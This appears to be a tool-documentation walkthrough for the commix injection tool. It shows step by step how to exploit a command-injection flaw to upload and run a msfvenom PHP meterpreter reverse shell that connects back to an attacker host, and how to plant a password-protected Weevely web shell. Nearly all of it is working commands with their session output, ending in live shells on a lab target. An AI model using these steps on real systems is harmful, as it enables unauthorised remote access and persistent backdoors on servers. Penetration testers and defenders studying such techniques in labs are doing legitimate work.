####1. Upload a (metasploit) PHP meterpreter shell on target host.

**Step 1: Create the PHP meterpreter shell (via msfvenom)**

`msfvenom -p php/meterpreter/reverse_tcp LHOST=192.168.178.3 LPORT=4444 -e php/base64 -f raw > /root/Desktop/msfvenom.php`

_**Note**: Don't forget to add "**<?php** " and " **?>**" in to msfvenom.php file_

**Step 2: Start the handler (via msfconsole)**
```
msf > use exploit/multi/handler
msf exploit(handler) > set payload php/meterpreter/reverse_tcp
payload => php/meterpreter/reverse_tcp
msf exploit(handler) > set LHOST 192.168.178.3
LHOST => 192.168.178.3
msf exploit(handler) > set LPORT 4444
LPORT => 4444
msf exploit(handler) > exploit
[*] Started reverse handler on 192.168.178.3:4444 
[*] Starting the payload handler...

```
**Step 3: Use commix to create "msfvenom.php" file on target's "/var/www/" directory and execute it.**

`root@kali:~/commix# python commix.py --url="http://192.168.178.4/cmd/normal.php?addr=INJECT_HERE" --file-write="/root/Desktop/msfvenom.php" --file-dest="/var/www/msfvenom.php" --os-cmd="php -f /var/www/msfvenom.php"`

**Step 4: Enjoy your shell!**

```
[*] Sending stage (40499 bytes) to 192.168.178.4
[*] Meterpreter session 1 opened (192.168.178.3:4444 -> 192.168.178.4:50450) at 2015-05-16 03:11:42 -0400

meterpreter > sysinfo
Computer    : debian
OS          : Linux debian 3.16.0-4-586 #1 Debian 3.16.7-ckt9-3~deb8u1 (2015-04-24) i686
Meterpreter : php/php
meterpreter > 
```

***

####2. Upload a Weevely PHP web shell on target host.

**Step 1 : Create the PHP web shell.**

```
weevely generate commix
[generate.php] Backdoor file 'weevely.php' created with password 'commix'
```

**Step 2 : Use commix to create "weevely.php" file on target's "var/www/html/cmd/" directory.**

`root@kali:~/commix# python commix.py --url="http://192.168.178.4/cmd/normal.php?addr=INJECT_HERE" --file-write="/root/Desktop/weevely.php" --file-dest="/var/www/html/cmd/"`

**Step 3 : Enjoy your shell!**

```
weevely http://192.168.178.4/cmd/weevely.php commix
      ________                     __
     |  |  |  |----.----.-.--.----'  |--.--.
     |  |  |  | -__| -__| |  | -__|  |  |  |
     |________|____|____|___/|____|__|___  | v1.1
                                     |_____|
              Stealth tiny web shell

[+] Browse filesystem, execute commands or list available modules with ':help'
[+] Current session: 'sessions/192.168.178.4/weevely.session'

www-data@debian:/var/www/html/cmd $ ls -la
total 16
drwxrwxrwx 2 root     root     4096 May 18 02:02 .
drwxrwxrwx 8 root     root     4096 May 14 01:49 ..
-rw-rw-rw- 1 root     root      353 May  8 03:28 normal.php
-rw-r--r-- 1 www-data www-data  606 May 18 02:02 weevely.php
```